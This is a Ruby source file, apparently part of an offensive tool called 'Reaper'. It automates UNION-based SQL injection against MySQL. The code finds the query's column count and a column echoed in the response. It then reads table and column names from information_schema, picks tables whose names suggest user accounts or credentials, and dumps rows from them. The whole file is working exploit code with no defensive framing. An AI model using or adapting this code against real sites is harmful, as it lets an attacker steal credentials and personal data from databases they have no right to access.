# frozen_string_literal: true

module Reaper
  # UNION-based extraction for a confirmed MySQL injection. Finds the column
  # count and a column whose value is echoed back, then reads the schema out of
  # information_schema and a few rows of the most interesting table. Every read
  # is wrapped in a marker so the value is unambiguous in the response.
  class UnionDump
    Result = Struct.new(:columns, :visible, :tables, :table, :fields, :rows, keyword_init: true)

    MARK    = "QAZ"                 # 0x51415a in the payloads below
    MAX_COLS = 10
    ERROR    = /different number of columns|error in your sql syntax|syntax error|unknown column|unrecognized token/i

    def initialize(requester, point, param, base)
      @req   = requester
      @point = point
      @param = param
      @base  = base
    end

    def run
      count, visible = viable_union
      return nil unless count && visible

      tables = read(count, visible, TABLES)
      return nil unless tables

      table  = choose(tables)
      fields = table ? read(count, visible, columns_of(table)) : nil
      rows   = table && fields ? read(count, visible, rows_of(table, fields)) : nil

      Result.new(columns: count, visible: visible, tables: tables, table: table, fields: fields, rows: rows)
    end

    private

    TABLES = "select group_concat(table_name separator 0x2c) " \
             "from information_schema.tables where table_schema=database()"

    def columns_of(table)
      "select group_concat(column_name separator 0x2c) " \
        "from information_schema.columns where table_name=0x#{hex(table)}"
    end

    def rows_of(table, fields)
      list = fields.split(",").map(&:strip).reject(&:empty?).join(",")
      "select group_concat(concat_ws(0x7c,#{list}) separator 0x0a) from #{table} limit 3"
    end

    # walk the column count up until a UNION stops erroring and a marker shows
    def viable_union
      (1..MAX_COLS).each do |count|
        markers = (1..count).map { |i| "0x#{hex("#{MARK}#{i}#{MARK}")}" }
        body    = fire("UNION SELECT #{markers.join(',')}").body
        next if body.match?(ERROR)

        visible = (1..count).find { |i| body.include?("#{MARK}#{i}#{MARK}") }
        return [count, visible] if visible
      end
      nil
    end

    # put the marker-wrapped subquery in the visible column, NULL elsewhere
    def read(count, visible, subquery)
      cols = (1..count).map do |i|
        i == visible ? "concat(0x51415a,(#{subquery}),0x51415a)" : "NULL"
      end
      body = fire("UNION SELECT #{cols.join(',')}").body
      body[/#{MARK}(.+?)#{MARK}/m, 1]
    end

    def choose(tables)
      list = tables.split(",").map(&:strip).reject(&:empty?)
      list.find { |name| name.match?(/user|account|member|admin|cred|login/i) } || list.first
    end

    def fire(sql)
      @req.fire(@point, @param, "#{@base} #{sql}-- -")
    end

    def hex(text)
      text.unpack1("H*")
    end
  end
end
